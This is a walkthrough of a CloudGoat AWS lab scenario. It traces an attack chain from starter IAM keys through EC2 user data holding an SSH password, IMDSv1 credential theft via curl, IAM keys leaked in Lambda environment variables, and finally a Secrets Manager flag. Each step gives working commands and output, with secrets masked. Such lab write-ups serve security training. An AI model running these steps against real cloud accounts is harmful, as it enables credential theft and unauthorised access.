# CloudGoat Scenario Writeup

**Difficulty:** Medium
**Target:** 98.81.118.9 (EC2 instance `i-0aaafc8c9eea870d0`, account `338071012525`, region `us-east-1`)
**Objective:** Starting from a set of AWS credentials, find the final flag stored in AWS Secrets Manager.

**Attack chain:**

    data-secrets (IAM user, starting creds)
      -> EC2 describe-instances (public IP, IMDSv1 enabled, instance role)
      -> EC2 describe-instance-attribute userData (plaintext SSH password)
      -> SSH as ec2-user
      -> IMDSv1 credential theft (role cg-ec2-role-lab)
      -> Lambda list-functions (env vars hold IAM user keys)
      -> lambda_user (cg-lambda-user-lab)
      -> Secrets Manager get-secret-value (final flag)

---

## Step 1: Identify the Starting Key

Confirm who the key belongs to and which account it is in.

```bash
aws sts get-caller-identity --profile data-secrets
```

Result:

```json
{
    "UserId": "AIDAU5NU2ISW6QHV4JFTK",
    "Account": "338071012525",
    "Arn": "arn:aws:iam::338071012525:user/cg-start-user-lab"
}
```

The key is a long-lived IAM user key (`AIDA` prefix) in account `338071012525`.

---

## Step 2: Enumerate EC2 Instances

List every instance in the region with full details.

```bash
aws ec2 describe-instances --region us-east-1 --profile data-secrets
```

Result (trimmed to the relevant fields):

```json
{
    "Reservations": [
        {
            "ReservationId": "r-0d70a2477549cebb8",
            "Instances": [
                {
                    "InstanceId": "i-0aaafc8c9eea870d0",
                    "InstanceType": "t3.micro",
                    "ImageId": "ami-03d34309a549afaf1",
                    "State": { "Name": "running" },
                    "PublicIpAddress": "98.81.118.9",
                    "PrivateIpAddress": "10.0.1.236",
                    "VpcId": "vpc-0cec2fd38a377ede6",
                    "SubnetId": "subnet-0e9baf5dde2a23ca2",
                    "IamInstanceProfile": {
                        "Arn": "arn:aws:iam::338071012525:instance-profile/cg-ec2-instance-profile-lab"
                    },
                    "SecurityGroups": [
                        { "GroupId": "sg-041b7352e49f10366", "GroupName": "cg-sg-lab" }
                    ],
                    "MetadataOptions": {
                        "HttpTokens": "optional",
                        "HttpPutResponseHopLimit": 1,
                        "HttpEndpoint": "enabled"
                    },
                    "Tags": [
                        { "Key": "Name", "Value": "cg-sensitive-ec2-lab" }
                    ]
                }
            ]
        }
    ]
}
```

What this tells us:

- The instance has a public IP, so it is reachable from the internet.
- It has an instance profile, so code on the box can get the role's credentials.
- `HttpTokens: optional` means IMDSv1 is enabled. A plain GET to the metadata
  service returns credentials with no session token.
- `HttpPutResponseHopLimit: 1` limits metadata access to processes on the
  instance itself, so the attacker needs a foothold on the box first.

---

## Step 3: Read the Instance User Data

User data is the startup script that runs at boot. It is often used to pass
secrets, and anyone with `ec2:DescribeInstanceAttribute` can read it.

```bash
aws ec2 describe-instance-attribute \
  --instance-id i-0aaafc8c9eea870d0 \
  --attribute userData \
  --region us-east-1 \
  --profile data-secrets \
  --output text \
  --query "UserData.Value" | base64 --decode
```

Result:

```bash
#!/bin/bash
echo "ec2-user:********" | chpasswd
sed -i 's/PasswordAuthentication no/PasswordAuthentication yes/g' /etc/ssh/sshd_config
service sshd restart
```

The script sets a plaintext password for `ec2-user`, enables password
authentication in `sshd`, and restarts the service. The password is masked.

---

## Step 4: SSH Into the Instance

```bash
ssh ec2-user@98.81.118.9
```

Result (trimmed):

```text
Warning: Permanently added '98.81.118.9' (ED25519) to the list of known hosts.
ec2-user@98.81.118.9's password:

   ,     #_
   ~\_  ####_        Amazon Linux 2
  ~~  \_#####\
  ...
[ec2-user@ip-10-0-1-236 ~]$
```

The password from user data was accepted. The shell is on host
`ip-10-0-1-236`, the instance's private address.

---

## Step 5: Steal the Instance Role Credentials (IMDSv1)

From the instance, list the role name attached to the metadata service, then
fetch its credentials.

```bash
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

Result:

```text
cg-ec2-role-lab
```

```bash
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/cg-ec2-role-lab
```

Result (keys and token masked):

```json
{
  "Code" : "Success",
  "LastUpdated" : "2026-12-03T06:00:52Z",
  "Type" : "AWS-HMAC",
  "AccessKeyId" : "ASIAU5NU2ISW************",
  "SecretAccessKey" : "********",
  "Token" : "********",
  "Expiration" : "2026-12-03T12:35:38Z"
}
```

`ASIA` prefixes mark temporary session credentials. They expire at the
`Expiration` time, so fetch them again after that point.

---

## Step 6: Load the Role Credentials and Verify

The credentials were saved to a new profile on the attacker machine.

```bash
aws configure --profile ec2role
# AWS Access Key ID: <AccessKeyId>
# AWS Secret Access Key: <SecretAccessKey>
# AWS Session Token: <Token>
# Default region name: us-east-1
# Default output format: json

aws sts get-caller-identity --profile ec2role
```

Result:

```json
{
    "UserId": "AROAU5NU2ISW7JVR6EDSK:i-0aaafc8c9eea870d0",
    "Account": "338071012525",
    "Arn": "arn:aws:sts::338071012525:assumed-role/cg-ec2-role-lab/i-0aaafc8c9eea870d0"
}
```

The session name is the instance ID, which confirms the credentials came from
this instance. The `AROA` prefix marks a role session.

---

## Step 7: Enumerate Lambda Functions

The role can read Lambda configuration. Listing functions shows their
environment variables.

```bash
aws lambda list-functions --region us-east-1 --profile ec2role
```

Result (trimmed):

```json
{
    "Functions": [
        {
            "FunctionName": "cg-lambda-function-lab",
            "FunctionArn": "arn:aws:lambda:us-east-1:338071012525:function:cg-lambda-function-lab",
            "Runtime": "python3.9",
            "Role": "arn:aws:iam::338071012525:role/cg-lambda-exec-role-lab",
            "Handler": "lambda_function.lambda_handler",
            "Timeout": 3,
            "MemorySize": 128,
            "Environment": {
                "Variables": {
                    "DB_USER_ACCESS_KEY": "AKIAU5NU2ISW****************",
                    "DB_USER_SECRET_KEY": "********"
                }
            },
            "LoggingConfig": {
                "LogGroup": "/aws/lambda/cg-lambda-function-lab"
            }
        }
    ]
}
```

The function stores a long-lived IAM user key pair in plaintext environment
variables. `AKIA` prefixes mark long-lived keys, unlike the `ASIA` session
keys from step 5.

---

## Step 8: Pivot to the Lambda IAM User

Save the leaked keys to a new profile and verify them.

```bash
aws configure --profile lambda_user
# AWS Access Key ID: <DB_USER_ACCESS_KEY>
# AWS Secret Access Key: <DB_USER_SECRET_KEY>
# Default region name: us-east-1
# Default output format: json

aws sts get-caller-identity --profile lambda_user
```

Result:

```json
{
    "UserId": "AIDAU5NU2ISWUMP7RLWJD",
    "Account": "338071012525",
    "Arn": "arn:aws:iam::338071012525:user/cg-lambda-user-lab"
}
```

The leaked keys belong to a different IAM user, `cg-lambda-user-lab`, so the
attacker now operates as that user.

---

## Step 9: List Secrets in Secrets Manager

```bash
aws secretsmanager list-secrets --region us-east-1 --profile lambda_user
```

Result (trimmed):

```json
{
    "SecretList": [
        {
            "ARN": "arn:aws:secretsmanager:us-east-1:338071012525:secret:cg-final-flag-lab-gqNWDM",
            "Name": "cg-final-flag-lab",
            "Description": "The final flag for the CloudGoat scenario",
            "Tags": [
                { "Key": "Stack", "Value": "CloudGoat" },
                { "Key": "Name", "Value": "cg-final-flag-lab" }
            ]
        }
    ]
}
```

`ListSecrets` returns names and descriptions but not values. The description
identifies the target.

---

## Step 10: Read the Secret Value

```bash
aws secretsmanager get-secret-value \
  --secret-id cg-final-flag-lab \
  --region us-east-1 \
  --profile lambda_user \
  --query SecretString --output text
```

Result:

```json
{"flag":"d4t4_s3cr3ts_4r3****"}
```

Reading the value needs `secretsmanager:GetSecretValue`, which is a separate
permission from `ListSecrets`.

---
![alt text](image-10.png)
## Flags

**Final flag: `d4t4_s3cr3ts_4r3****`**

---
